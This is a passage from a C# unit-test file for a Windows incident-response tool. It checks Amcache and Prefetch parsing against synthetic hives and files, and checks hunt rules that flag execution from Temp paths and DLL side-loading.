                    result.RecoveryFailed && result.Files.Count == 1 &&
                    result.Programs.Single().ProgramName == "Tool" && result.ParserNotes.Any(n => n.Contains(scenario == "link" ? "symbolic link keys skipped: 1" :
                        scenario == "duplicate" || scenario == "badchild" || scenario == "badvalue" ? "Invalid or duplicate" :
                        blocked || scenario == "overflow" ? "limit" : "Access denied"));
                if (scenario == "partial" || scenario == "skipped") return attempts == (scenario == "skipped" ? 2 : 1) && result.RecoveryFailed &&
                    result.Programs.Single().ProgramName == "Tool" && result.Files.Count == 1 && !result.ParserNotes.Contains("branch present but empty") &&
                    result.ParserNotes.Count(n => n.StartsWith("reg load recovery failed:")) == 1 &&
                    result.ParserNotes.Contains(OfflineHiveCopy.LogSkippedPrefix + "test") == (scenario == "skipped");
                if (scenario == "dirtycap") return attempts == 0 && result.Incomplete && result.ParserNotes.Any(n => n.Contains("Dirty Amcache"));
                if (scenario == "depth") return attempts == 0 && result.Incomplete && result.ParserNotes.Single().EndsWith("subtrees: 2")
                    && result.Programs.Count == 1 && result.Files.Count == 1;
                if (scenario == "names" || scenario == "hex")
                    return attempts == 0 && result.Incomplete && result.ParserNotes.Single().Contains("limit") && result.Programs.Count == 0;
                if (scenario == "corrupt" || scenario == "garbage") return attempts == 1 && result.RegLoadFailed;
                if (scenario == "recovery")
                {
                    var warnings = new List<string>();
                    RawArtifactCsvDeriver.DeriveInto(dir, warnings);
                    return attempts == 2 && result.RecoveryFailed && result.Files.Count == 1 &&
                        warnings.Any(w => w.Contains("Amcache rows come from the offline hive reader") && w.Contains("elevation may be required"));
                }
                if (attempts != 0) return false;
                if (scenario == "cap") return result.Incomplete && result.ParserNotes.Single().Contains("limit");
                if (scenario == "absent") return result.Failed && result.ParserNotes.Single().StartsWith("No Amcache program/file branch");
                var p = result.Programs.Single();
                var f = result.Files.Single();
                return !result.Failed && (scenario == "replay" || result.ParserNotes.Count == 0) &&
                    p.RegistryKey == program + @"\parent\leaf" && f.RegistryKey == file + @"\item" &&
                    p.ProgramName == "Tool" && p.Publisher == "%TEMP%" && p.ProductName == @"one\0two" &&
                    p.Version == "0xf" && p.InstallDate == "0x100000001" && p.ProgramId == "00FF" &&
                    f.Hash == hash && f.Path == @"c:\tool.exe";
            }
            finally
            {
                AmcacheParser.OpenForTest = null;
                AmcacheParser.MountForTest = null;
                ShimCacheParser.ConfigureRegForTest = null;
                AmcacheParser.WorkForTest = AmcacheParser.PathsForTest = AmcacheParser.OutputForTest = 0;
                AmcacheParser.KeyLimitForTest = 0;
                ShimCacheParser.FailRegForTest = null;
                Directory.Delete(dir, true);
            }
        }

        private static bool AmcacheCopyFailures()
        {
            string path = Path.Combine(Path.GetTempPath(), "amcache-copy-test-" + Guid.NewGuid().ToString("N"));
            try
            {
                var original = new IOException("synthetic copy failure");
                try
                {
                    IR_Collect.Collectors.ExecutionArtifactCollector.CopyAmcacheWithCleanup(path, delegate
                    {
                        File.WriteAllText(path, "partial");
                        throw original;
                    });
                    return false;
                }
                catch (IOException ex) { if (!object.ReferenceEquals(ex, original) || File.Exists(path)) return false; }
                int attempts = 0;
                try
                {
                    IR_Collect.Collectors.ExecutionArtifactCollector.CopyAmcacheSet("Amcache.hve", path, delegate(string src, string dst, bool optional)
                    {
                        attempts++;
                        if (optional != (src.EndsWith("LOG1") || src.EndsWith("LOG2"))) throw new Exception("optional mismatch");
                        if (!src.EndsWith("LOG2")) throw new IOException(src + " failed");
                    });
                    return false;
                }
                catch (IOException ex) { return attempts == 3 && ex.Message.Contains("Amcache.hve failed") && ex.Message.Contains("LOG1 failed") && !ex.Message.Contains("optional mismatch"); }
            }
            finally { if (File.Exists(path)) File.Delete(path); }
        }

        private static bool AmcacheLegacyNumbered()
        {
            string dir = CreateTempDir("IRCollectAmcacheLegacy_");
            int attempts = 0;
            ShimCacheParser.FailRegForTest = () => attempts++;
            try
            {
                const string progId = "0000e2ce9887c6c3734778b91e2495348be900000904";
                const string sha1 = "0e4ea4b06d5c812f9d2d029d0a7bc4329f18be95";
                const string filePath = @"C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe";
                const string fileKeyPath = @"Root\File\{12345678-1234-1234-1234-1234567890ab}\20000505a";
                const string progKeyPath = @"Root\Programs\" + progId;
                var fileLastWrite = new DateTime(2020, 9, 18, 22, 37, 35, DateTimeKind.Utc);

                var builder = new SyntheticRegfBuilder();
                var progKey = builder.Root.EnsurePath(progKeyPath);
                progKey.AddValue(SyntheticRegfValue.Sz("0", "VMware Tools"));
                progKey.AddValue(SyntheticRegfValue.Sz("1", "11.0.6.15940789"));
                progKey.AddValue(SyntheticRegfValue.Sz("2", "VMware, Inc."));
                progKey.AddValue(SyntheticRegfValue.Qword("a", 1600468650UL));

                var fileKey = builder.Root.EnsurePath(fileKeyPath, fileLastWrite);
                fileKey.AddValue(SyntheticRegfValue.Sz("15", filePath));
                fileKey.AddValue(SyntheticRegfValue.Sz("101", "0000" + sha1));
                fileKey.AddValue(SyntheticRegfValue.Sz("100", progId));
                fileKey.AddValue(SyntheticRegfValue.Sz("0", "VMware Tools Product"));
                fileKey.AddValue(SyntheticRegfValue.Sz("1", "VMware, Inc."));
                fileKey.AddValue(SyntheticRegfValue.Dword("16", 1u));
                fileKey.AddValue(SyntheticRegfValue.Qword("17", 132449422550000000UL));

                // Empty key and key with only unused values must still be skipped.
                builder.Root.EnsurePath(@"Root\File\{12345678-1234-1234-1234-1234567890ab}\emptykey", fileLastWrite);
                var ignoredKey = builder.Root.EnsurePath(@"Root\File\{12345678-1234-1234-1234-1234567890ab}\ignoredonly", fileLastWrite);
                ignoredKey.AddValue(SyntheticRegfValue.Dword("16", 1u));
                ignoredKey.AddValue(SyntheticRegfValue.Qword("17", 132449422550000000UL));

                string hivePath = builder.WriteTo(Path.Combine(dir, "Amcache.hve"));
                var result = AmcacheParser.ParseHive(hivePath);
                if (attempts != 0 || result.Failed || result.ParserNotes.Count != 0) return false;
                if (result.Programs.Count != 1 || result.Files.Count != 1) return false;

                var p = result.Programs[0];
                var f = result.Files[0];
                return p.RegistryKey == progKeyPath &&
                    p.ProgramName == "VMware Tools" &&
                    p.Version == "11.0.6.15940789" &&
                    p.Publisher == "VMware, Inc." &&
                    string.IsNullOrEmpty(p.ProductName) &&
                    string.IsNullOrEmpty(p.UninstallString) &&
                    p.InstallDate == "2020-09-18T22:37:30.0000000Z" &&
                    p.ProgramId == progId &&
                    p.ParserNote == @"Legacy Amcache program row (Root\Programs); fields vary by Windows build." &&
                    f.RegistryKey == fileKeyPath &&
                    f.Path == filePath &&
                    f.FileName == "VGAuthService.exe" &&
                    f.Hash == sha1 &&
                    f.ProgramId == progId &&
                    f.ProductName == "VMware Tools Product" &&
                    f.Publisher == "VMware, Inc." &&
                    f.FirstObservedTime == "2020-09-18T22:37:35.0000000Z" &&
                    string.IsNullOrEmpty(f.ExecutedTime) &&
                    f.ParserNote == @"Legacy Amcache file row (Root\File); FirstObservedTime is the key's last write time.";
            }
            finally
            {
                ShimCacheParser.FailRegForTest = null;
                Directory.Delete(dir, true);
            }
        }

        private static bool AmcacheModernIgnoresNumbered()
        {
            string dir = CreateTempDir("IRCollectAmcacheModernNum_");
            int attempts = 0;
            ShimCacheParser.FailRegForTest = () => attempts++;
            try
            {
                const string sha1 = "1111111111111111111111111111111111111111";

                var numberedOnly = new SyntheticRegfBuilder();
                var p1 = numberedOnly.Root.EnsurePath(@"Root\InventoryApplication\0000prog");
                p1.AddValue(SyntheticRegfValue.Sz("0", "LegacyProg"));
                p1.AddValue(SyntheticRegfValue.Sz("1", "1.0"));
                p1.AddValue(SyntheticRegfValue.Sz("2", "Pub"));
                p1.AddValue(SyntheticRegfValue.Qword("a", 1600468650UL));
                var f1 = numberedOnly.Root.EnsurePath(@"Root\InventoryApplicationFile\item");
                f1.AddValue(SyntheticRegfValue.Sz("15", @"C:\temp\evil.exe"));
                f1.AddValue(SyntheticRegfValue.Sz("101", "0000" + sha1));
                f1.AddValue(SyntheticRegfValue.Sz("100", "0000prog"));
                f1.AddValue(SyntheticRegfValue.Sz("0", "Prod"));
                f1.AddValue(SyntheticRegfValue.Sz("1", "Pub"));
                var r1 = AmcacheParser.ParseHive(numberedOnly.WriteTo(Path.Combine(dir, "Amcache1.hve")));
                if (attempts != 0 || !r1.Failed || r1.Programs.Count != 0 || r1.Files.Count != 0) return false;
                if (!r1.ParserNotes.Any(n => n.Contains("schema variant?"))) return false;

                var mixed = new SyntheticRegfBuilder();
                var p2 = mixed.Root.EnsurePath(@"Root\InventoryApplication\0000prog2");
                p2.AddValue(SyntheticRegfValue.Sz("Name", "ModernProg"));
                p2.AddValue(SyntheticRegfValue.Sz("0", "WrongProg"));
                p2.AddValue(SyntheticRegfValue.Sz("1", "9.9"));
                p2.AddValue(SyntheticRegfValue.Sz("2", "WrongPub"));
                p2.AddValue(SyntheticRegfValue.Qword("a", 1600468650UL));
                var f2 = mixed.Root.EnsurePath(@"Root\InventoryApplicationFile\item2");
                f2.AddValue(SyntheticRegfValue.Sz("LowerCaseLongPath", @"C:\modern.exe"));
                f2.AddValue(SyntheticRegfValue.Sz("15", @"C:\wrong.exe"));
                f2.AddValue(SyntheticRegfValue.Sz("101", "0000" + sha1));
                f2.AddValue(SyntheticRegfValue.Sz("100", "wrongid"));
                f2.AddValue(SyntheticRegfValue.Sz("0", "WrongProd"));
                f2.AddValue(SyntheticRegfValue.Sz("1", "WrongPub"));
                var r2 = AmcacheParser.ParseHive(mixed.WriteTo(Path.Combine(dir, "Amcache2.hve")));
                if (attempts != 0 || r2.Failed || r2.Programs.Count != 1 || r2.Files.Count != 1) return false;

                var prog = r2.Programs[0];
                var file = r2.Files[0];
                return prog.ProgramName == "ModernProg" &&
                    string.IsNullOrEmpty(prog.Version) &&
                    string.IsNullOrEmpty(prog.Publisher) &&
                    string.IsNullOrEmpty(prog.InstallDate) &&
                    string.IsNullOrEmpty(prog.ProgramId) &&
                    file.Path == @"C:\modern.exe" &&
                    file.FileName == "modern.exe" &&
                    string.IsNullOrEmpty(file.Hash) &&
                    string.IsNullOrEmpty(file.ProgramId) &&
                    string.IsNullOrEmpty(file.ProductName) &&
                    string.IsNullOrEmpty(file.Publisher) &&
                    string.IsNullOrEmpty(file.FirstObservedTime);
            }
            finally
            {
                ShimCacheParser.FailRegForTest = null;
                Directory.Delete(dir, true);
            }
        }

        private static bool AmcacheLegacyPartialKeys()
        {
            string dir = CreateTempDir("IRCollectAmcachePartial_");
            int attempts = 0;
            ShimCacheParser.FailRegForTest = () => attempts++;
            try
            {
                const string sha1 = "2222222222222222222222222222222222222222";
                const string vol = @"Root\File\{aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa}\";
                var goodTime = new DateTime(2020, 9, 18, 22, 37, 35, DateTimeKind.Utc);
                var oldTime = new DateTime(1975, 1, 1, 0, 0, 0, DateTimeKind.Utc);

                var builder = new SyntheticRegfBuilder();
                builder.Root.EnsurePath(vol + "hashonly", goodTime)
                    .AddValue(SyntheticRegfValue.Sz("101", "0000" + sha1));
                var pathOnlyKey = builder.Root.EnsurePath(vol + "pathonly", DateTime.MinValue);
                pathOnlyKey.AddValue(SyntheticRegfValue.Sz("15", @"C:\Windows\Temp\nohash.exe"));
                pathOnlyKey.AddValue(SyntheticRegfValue.Sz("LastRunTime", "2020-09-18T23:00:00Z"));
                var badTimeKey = builder.Root.EnsurePath(vol + "badtime", oldTime);
                badTimeKey.AddValue(SyntheticRegfValue.Sz("15", @"C:\badtime.exe"));
                badTimeKey.AddValue(SyntheticRegfValue.Sz("101", "0000" + sha1));
                builder.Root.EnsurePath(vol + "shorthash", goodTime)
                    .AddValue(SyntheticRegfValue.Sz("101", "00001234"));

                var result = AmcacheParser.ParseHive(builder.WriteTo(Path.Combine(dir, "Amcache.hve")));
                if (attempts != 0 || result.Failed || result.Files.Count != 3) return false;

                var byKey = result.Files.ToDictionary(x => x.RegistryKey, StringComparer.OrdinalIgnoreCase);
                AmcacheFileRecord hashOnly, pathOnly, badTime;
                if (!byKey.TryGetValue(vol + "hashonly", out hashOnly) ||
                    !byKey.TryGetValue(vol + "pathonly", out pathOnly) ||
                    !byKey.TryGetValue(vol + "badtime", out badTime))
                    return false;

                return string.IsNullOrEmpty(hashOnly.Path) &&
                    string.IsNullOrEmpty(hashOnly.FileName) &&
                    hashOnly.Hash == sha1 &&
                    hashOnly.FirstObservedTime == "2020-09-18T22:37:35.0000000Z" &&
                    string.IsNullOrEmpty(hashOnly.ExecutedTime) &&
                    hashOnly.ParserNote.StartsWith(@"Legacy Amcache file row (Root\File);", StringComparison.Ordinal) &&
                    hashOnly.ParserNote.Contains("path not present") &&
                    !hashOnly.ParserNote.Contains("sha1 missing") &&
                    pathOnly.Path == @"C:\Windows\Temp\nohash.exe" &&
                    pathOnly.FileName == "nohash.exe" &&
                    string.IsNullOrEmpty(pathOnly.Hash) &&
                    string.IsNullOrEmpty(pathOnly.FirstObservedTime) &&
                    string.IsNullOrEmpty(pathOnly.ExecutedTime) &&
                    pathOnly.ParserNote.StartsWith(@"Legacy Amcache file row (Root\File);", StringComparison.Ordinal) &&
                    pathOnly.ParserNote.Contains("sha1 missing") &&
                    !pathOnly.ParserNote.Contains("path not present") &&
                    badTime.Path == @"C:\badtime.exe" &&
                    badTime.Hash == sha1 &&
                    string.IsNullOrEmpty(badTime.FirstObservedTime) &&
                    string.IsNullOrEmpty(badTime.ExecutedTime);
            }
            finally
            {
                ShimCacheParser.FailRegForTest = null;
                Directory.Delete(dir, true);
            }
        }

        private static bool AmcacheLegacyFallbacks()
        {
            string dir = CreateTempDir("IRCollectAmcacheFallback_");
            int attempts = 0;
            ShimCacheParser.FailRegForTest = () => attempts++;
            try
            {
                const string sha1 = "3333333333333333333333333333333333333333";
                const string vol = @"Root\File\{bbbbbbbb-bbbb-bbbb-bbbb-bbbbbbbbbbbb}\";
                var goodTime = new DateTime(2020, 9, 18, 22, 37, 35, DateTimeKind.Utc);
                var builder = new SyntheticRegfBuilder();
                // Value 101 that is not hex must not become a hash; the named Sha1 is used instead.
                var badHex = builder.Root.EnsurePath(vol + "badhex", goodTime);
                badHex.AddValue(SyntheticRegfValue.Sz("15", @"C:\badhex.exe"));
                badHex.AddValue(SyntheticRegfValue.Sz("101", "0000" + new string('Z', 40)));
                badHex.AddValue(SyntheticRegfValue.Sz("Sha1", sha1));
                var zOnly = builder.Root.EnsurePath(vol + "zonly", goodTime);
                zOnly.AddValue(SyntheticRegfValue.Sz("15", @"C:\zonly.exe"));
                zOnly.AddValue(SyntheticRegfValue.Sz("101", new string('Z', 44)));
                // No usable key time: the named time is used and the note does not claim LastWrite.
                var noTime = builder.Root.EnsurePath(vol + "notime", DateTime.MinValue);
                noTime.AddValue(SyntheticRegfValue.Sz("15", @"C:\notime.exe"));
                noTime.AddValue(SyntheticRegfValue.Sz("LinkDate", "2020-01-01T00:00:00Z"));
                // Invalid numbered install date falls back to the named InstallDate.
                var program = builder.Root.EnsurePath(@"Root\Programs\0000prog");
                program.AddValue(SyntheticRegfValue.Sz("0", "Tool"));
                program.AddValue(SyntheticRegfValue.Qword("a", 0UL));
                program.AddValue(SyntheticRegfValue.Sz("InstallDate", "2019-05-05"));

                var result = AmcacheParser.ParseHive(builder.WriteTo(Path.Combine(dir, "Amcache.hve")));
                if (attempts != 0 || result.Failed || result.Files.Count != 3 || result.Programs.Count != 1) return false;
                var byKey = result.Files.ToDictionary(x => x.RegistryKey, StringComparer.OrdinalIgnoreCase);
                AmcacheFileRecord hex, z, none;
                if (!byKey.TryGetValue(vol + "badhex", out hex) || !byKey.TryGetValue(vol + "zonly", out z) ||
                    !byKey.TryGetValue(vol + "notime", out none))
                    return false;
                return hex.Hash == sha1 &&
                    string.IsNullOrEmpty(z.Hash) && z.ParserNote.Contains("sha1 missing") &&
                    none.FirstObservedTime == "2020-01-01T00:00:00Z" &&
                    none.ParserNote.Contains("key last write time unavailable") &&
                    !none.ParserNote.Contains("FirstObservedTime is the key's last write time") &&
                    hex.ParserNote.Contains("FirstObservedTime is the key's last write time") &&
                    result.Programs[0].InstallDate == "2019-05-05";
            }
            finally
            {
                ShimCacheParser.FailRegForTest = null;
                Directory.Delete(dir, true);
            }
        }

        private static bool AmcacheLegacyBadInstallDate()
        {
            string dir = CreateTempDir("IRCollectAmcacheInstallDate_");
            int attempts = 0;
            ShimCacheParser.FailRegForTest = () => attempts++;
            try
            {
                var builder = new SyntheticRegfBuilder();
                Action<string, string, SyntheticRegfValue> addProg = delegate(string id, string name, SyntheticRegfValue aVal)
                {
                    var k = builder.Root.EnsurePath(@"Root\Programs\" + id);
                    if (name != null) k.AddValue(SyntheticRegfValue.Sz("0", name));
                    k.AddValue(aVal);
                };
                addProg("p_zero", "Zero", SyntheticRegfValue.Qword("a", 0UL));
                addProg("p_neg", "Neg", SyntheticRegfValue.Qword("a", unchecked((ulong)-100L)));
                addProg("p_neg1", "Neg1", SyntheticRegfValue.Qword("a", ulong.MaxValue));
                addProg("p_before1990", "Old", SyntheticRegfValue.Qword("a", 631151999UL));
                addProg("p_after2100", "Future", SyntheticRegfValue.Qword("a", 4133980800UL));
                addProg("p_huge", "Huge", SyntheticRegfValue.Qword("a", 0x7FFFFFFFFFFFFFFFUL));
                addProg("p_text", "Text", SyntheticRegfValue.Sz("a", "not-a-number"));
                addProg("p_dword_max", "DwordMax", SyntheticRegfValue.Dword("a", 0xFFFFFFFFu));
                addProg("p_only_a", null, SyntheticRegfValue.Qword("a", 0UL));
                addProg("p_min_ok", "MinOk", SyntheticRegfValue.Qword("a", 631152000UL));
                addProg("p_max_ok", "MaxOk", SyntheticRegfValue.Qword("a", 4133980799UL));

                var result = AmcacheParser.ParseHive(builder.WriteTo(Path.Combine(dir, "Amcache.hve")));
                if (attempts != 0 || result.Failed || result.Programs.Count != 11) return false;

                var byId = result.Programs.ToDictionary(x => x.ProgramId, StringComparer.Ordinal);
                foreach (string bad in new[] { "p_zero", "p_neg", "p_neg1", "p_before1990", "p_after2100", "p_huge", "p_text", "p_dword_max", "p_only_a" })
                {
                    AmcacheProgramRecord rec;
                    if (!byId.TryGetValue(bad, out rec) || !string.IsNullOrEmpty(rec.InstallDate))
                        return false;
                }
                return byId["p_min_ok"].InstallDate == "1990-01-01T00:00:00.0000000Z" &&
                    byId["p_max_ok"].InstallDate == "2100-12-31T23:59:59.0000000Z";
            }
            finally
            {
                ShimCacheParser.FailRegForTest = null;
                Directory.Delete(dir, true);
            }
        }

        private static bool AmcacheLegacyMountedLastWrite()
        {
            string dir = CreateTempDir("IRCollectAmcacheMountedLegacy_");
            try
            {
                const string sha1 = "3333333333333333333333333333333333333333";
                const string progId = "0000aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa00000904";
                var fileLastWrite = new DateTime(2020, 9, 18, 22, 37, 35, DateTimeKind.Utc);
                var leafValues = new Dictionary<string, string>
                {
                    { "15", @"C:\Program Files\App\app.exe" },
                    { "101", "0000" + sha1 },
                    { "100", progId }
                };

                ShimCacheParser.FailRegForTest = null;
                ShimCacheParser.ConfigureRegForTest = psi =>
                {
                    psi.FileName = Path.Combine(Environment.SystemDirectory, "cmd.exe");
                    psi.Arguments = "/d /c exit /b 0";
                    return 5000;
                };
                AmcacheParser.OpenForTest = key =>
                {
                    if (key == @"Root\File")
                        return new AmcacheParser.MountedKey { SubKeys = 1, Values = 0, Children = () => new[] { "vol1" } };
                    if (key == @"Root\File\vol1")
                        return new AmcacheParser.MountedKey { SubKeys = 1, Values = 0, Children = () => new[] { "20000505a" } };
                    if (key == @"Root\File\vol1\20000505a")
                        return new AmcacheParser.MountedKey
                        {
                            SubKeys = 0,
                            Values = (uint)leafValues.Count,
                            LastWritten = fileLastWrite,
                            Children = () => new string[0],
                            NameAt = (i, cap) => leafValues.Keys.ElementAt((int)i),
                            Query = n => new AmcacheParser.ValueInfo { Type = (uint)RegistryValueKind.String, Size = (uint)(2 + 2 * leafValues[n].Length) },
                            Read = (n, info) => leafValues[n]
                        };
                    return null;
                };

                string path = Path.Combine(dir, "Amcache.hve");
                File.WriteAllBytes(path, new byte[10]);
                var result = AmcacheParser.ParseHive(path);
                if (result.Incomplete || result.RecoveryFailed || result.RegLoadFailed || result.FallbackUsed) return false;
                if (result.Programs.Count != 0 || result.Files.Count != 1) return false;

                var f = result.Files[0];
                return f.RegistryKey == @"Root\File\vol1\20000505a" &&
                    f.Path == @"C:\Program Files\App\app.exe" &&
                    f.FileName == "app.exe" &&
                    f.Hash == sha1 &&
                    f.ProgramId == progId &&
                    f.FirstObservedTime == "2020-09-18T22:37:35.0000000Z" &&
                    string.IsNullOrEmpty(f.ExecutedTime) &&
                    f.ParserNote == @"Legacy Amcache file row (Root\File); FirstObservedTime is the key's last write time.";
            }
            finally
            {
                AmcacheParser.OpenForTest = null;
                ShimCacheParser.ConfigureRegForTest = null;
                Directory.Delete(dir, true);
            }
        }

        // Guided Hunt: execution evidence (Amcache/ShimCache/BAM/Process) for an executable in a
        // user-writable / suspicious location raises the suspicious-path execution rule (T1204); a binary
        // under Program Files must NOT trip it.
        private static bool GuidedHunt_flags_execution_from_suspicious_path()
        {
            try
            {
                var store = new IR_Collect.Analysis.Correlation.FactStore();
                var bad = new IR_Collect.Analysis.Correlation.Fact("Amcache_file_Executed_0", DateTime.UtcNow, "Amcache", "Executed");
                bad.AddEntity("Path", "C:\\Users\\bob\\AppData\\Local\\Temp\\evil.exe");
                var ok = new IR_Collect.Analysis.Correlation.Fact("Amcache_file_Executed_1", DateTime.UtcNow, "Amcache", "Executed");
                ok.AddEntity("Path", "C:\\Program Files\\7-Zip\\7zG.exe");
                store.AppendFacts(new[] { bad, ok });

                var c = new IR_Collect.Analysis.CaseData();
                c.FactStore = store;
                var res = IR_Collect.Analysis.GuidedHuntPack.Evaluate(c, true);

                var m = res.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-EXEC-SUSPATH-001", StringComparison.Ordinal));
                if (m == null) return false;
                if (!string.Equals(m.AttackTechniqueId, "T1204", StringComparison.Ordinal)) return false;
                // Evidence must show the Temp path, and Program Files must not have caused a separate hit.
                bool tempShown = m.Evidence != null && m.Evidence.Any(e => e != null && e.IndexOf("\\Temp\\evil.exe", StringComparison.OrdinalIgnoreCase) >= 0);
                bool programFilesLeaked = m.Evidence != null && m.Evidence.Any(e => e != null && e.IndexOf("7zG.exe", StringComparison.OrdinalIgnoreCase) >= 0);
                return tempShown && !programFilesLeaked;
            }
            catch
            {
                return false;
            }
        }

        // Prefetch hardening (code-review follow-up): malformed/truncated input must fail gracefully to
        // null (never throw / never OOB), and the v23 (Vista/Win7) branch (1 last run @0x80, run count
        // @0x98) must parse, locking those version-specific offsets.
        private static bool Prefetch_handles_v23_and_malformed_inputs()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_pfm_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(dir);
                // Malformed: empty, too-short, and a long buffer with no "SCCA" signature -> all null.
                string empty = Path.Combine(dir, "EMPTY.pf"); File.WriteAllBytes(empty, new byte[0]);
                string shortf = Path.Combine(dir, "SHORT.pf"); File.WriteAllBytes(shortf, new byte[16]);
                string nosig = Path.Combine(dir, "NOSIG.pf"); File.WriteAllBytes(nosig, new byte[0x100]);
                if (IR_Collect.Utils.PrefetchParser.ParseFile(empty) != null) return false;
                if (IR_Collect.Utils.PrefetchParser.ParseFile(shortf) != null) return false;
                if (IR_Collect.Utils.PrefetchParser.ParseFile(nosig) != null) return false;

                // v23: version=23, "SCCA", exe @0x10, last run @0x80, run count @0x98.
                byte[] buf = new byte[0xA0];
                BitConverter.GetBytes(23).CopyTo(buf, 0x00);
                buf[4] = 0x53; buf[5] = 0x43; buf[6] = 0x43; buf[7] = 0x41; // "SCCA"
                Encoding.Unicode.GetBytes("OLD.EXE").CopyTo(buf, 0x10);
                var when = new DateTime(2020, 1, 2, 3, 4, 5, DateTimeKind.Utc);
                BitConverter.GetBytes(when.ToFileTimeUtc()).CopyTo(buf, 0x80);
                BitConverter.GetBytes(7).CopyTo(buf, 0x98);
                string v23 = Path.Combine(dir, "OLD.EXE-1.pf"); File.WriteAllBytes(v23, buf);

                var e = IR_Collect.Utils.PrefetchParser.ParseFile(v23);
                return e != null
                    && e.FormatVersion == 23 && e.RunCount == 7
                    && string.Equals(e.ExecutableName, "OLD.EXE", StringComparison.Ordinal)
                    && e.LastRunTimesUtc.Count == 1
                    && e.LastRunTimesUtc[0].ToString("yyyy-MM-ddTHH:mm:ss") == "2020-01-02T03:04:05";
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(dir)) try { Directory.Delete(dir, true); } catch { } } catch { }
            }
        }

        // Guided Hunt: a Prefetch fact that loaded a file from a user-writable path (ReferencedFile entity)
        // must raise the DLL side-loading rule (T1574.002), with the loaded file shown in the evidence.
        private static bool GuidedHunt_flags_prefetch_dll_sideload()
        {
            try
            {
                var store = new IR_Collect.Analysis.Correlation.FactStore();
                var f = new IR_Collect.Analysis.Correlation.Fact("Prefetch_0_run_0", DateTime.UtcNow, "Prefetch", "Executed");
                f.AddEntity("FileName", "TRUSTED.EXE");
                f.AddEntity("ReferencedFile", "\\VOLUME{1}\\USERS\\BOB\\APPDATA\\LOCAL\\TEMP\\EVIL.DLL");
                // A normal system-DLL load (no ReferencedFile entity) must NOT trip the rule on its own.
                var g = new IR_Collect.Analysis.Correlation.Fact("Prefetch_1_run_0", DateTime.UtcNow, "Prefetch", "Executed");
                g.AddEntity("FileName", "NOTEPAD.EXE");
                store.AppendFacts(new[] { f, g });

                var c = new IR_Collect.Analysis.CaseData();
                c.FactStore = store;
                var res = IR_Collect.Analysis.GuidedHuntPack.Evaluate(c, true);

                var m = res.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-PF-SIDELOAD-001", StringComparison.Ordinal));
                if (m == null) return false;
                if (!string.Equals(m.AttackTechniqueId, "T1574.002", StringComparison.Ordinal)) return false;
                // Evidence must surface the loaded suspicious file.
                return m.Evidence != null && m.Evidence.Any(e => e != null && e.IndexOf("EVIL.DLL", StringComparison.OrdinalIgnoreCase) >= 0);
            }
            catch
            {
                return false;
            }
        }

        // Prefetch: a synthetic uncompressed v30 .pf with known fields locks the SCCA offsets (exe @0x10,
        // hash @0x4C, last-run @0x80, run count @0xC8) that were validated 60/60 vs PECmd; plus the
        // normalizer turns it into an Executed fact carrying the exe FileName entity.
        private static bool Prefetch_parses_v30_and_normalizer_emits_executed_facts()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_pf_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(dir);
                byte[] buf = new byte[0xD0];
                BitConverter.GetBytes(30).CopyTo(buf, 0x00);                     // format version 30
                buf[4] = 0x53; buf[5] = 0x43; buf[6] = 0x43; buf[7] = 0x41;      // "SCCA"
                Encoding.Unicode.GetBytes("TEST.EXE").CopyTo(buf, 0x10);         // exe name (UTF-16, null-term by zero-fill)
                BitConverter.GetBytes((uint)0xDEADBEEF).CopyTo(buf, 0x4C);       // prefetch hash
                var when = new DateTime(2025, 3, 14, 9, 30, 0, DateTimeKind.Utc);
                BitConverter.GetBytes(when.ToFileTimeUtc()).CopyTo(buf, 0x80);   // most recent run time
                BitConverter.GetBytes(42).CopyTo(buf, 0xC8);                     // run count
                string pf = Path.Combine(dir, "TEST.EXE-12345678.pf");
                File.WriteAllBytes(pf, buf);

                var e = IR_Collect.Utils.PrefetchParser.ParseFile(pf);
                if (e == null) return false;
                if (!string.Equals(e.ExecutableName, "TEST.EXE", StringComparison.Ordinal)) return false;
                if (e.FormatVersion != 30 || e.RunCount != 42) return false;
                if (!string.Equals(e.Hash, "DEADBEEF", StringComparison.OrdinalIgnoreCase)) return false;
                if (e.LastRunTimesUtc.Count < 1) return false;
                if (e.LastRunTimesUtc[0].ToString("yyyy-MM-ddTHH:mm:ss") != "2025-03-14T09:30:00") return false;

                var facts = IR_Collect.Analysis.Correlation.Normalizers.PrefetchNormalizer.ToFacts(dir);
                return facts.Any(f => string.Equals(f.Source, "Prefetch", StringComparison.Ordinal)
                    && string.Equals(f.Action, "Executed", StringComparison.Ordinal)
                    && f.EntityRefs != null && f.EntityRefs.Any(en => string.Equals(en.Value, "TEST.EXE", StringComparison.OrdinalIgnoreCase)));
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(dir)) try { Directory.Delete(dir, true); } catch { } } catch { }
            }
        }

        // Phase 4.2 hotfix: the 7-day recent-file scan must honor a wall-clock budget so live collection
        // can't run away on a large profile. An expired budget truncates immediately; an unlimited budget
        // still finds a freshly-modified file.
        private static bool RecentFileScan_respects_time_budget()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_rfs_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(Path.Combine(dir, "fresh.txt"), "x"); // modified now = within 7 days

                int c1; bool t1;
                IR_Collect.Collectors.UserActivityCollector.ScanRootForTest(dir, -1, out c1, out t1);
                if (!t1) return false; // expired budget -> truncated

                int c2; bool t2;
                IR_Collect.Collectors.UserActivityCollector.ScanRootForTest(dir, 0, out c2, out t2);
                return !t2 && c2 >= 1; // unlimited -> not truncated, finds the recent file
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(dir)) try { Directory.Delete(dir, true); } catch { } } catch { }
            }
        }

        // Phase 5.2: the input folder is SHA-256-hashed at load time and the digest + per-file manifest
        // must reach the summary output, tying the report to exactly the evidence it consumed. We use the
        // textbook SHA-256 of "abc" as a known-answer check on the hashing.
        private static bool EvidenceManifest_hashes_inputs_and_summary_carries_digest()
        {
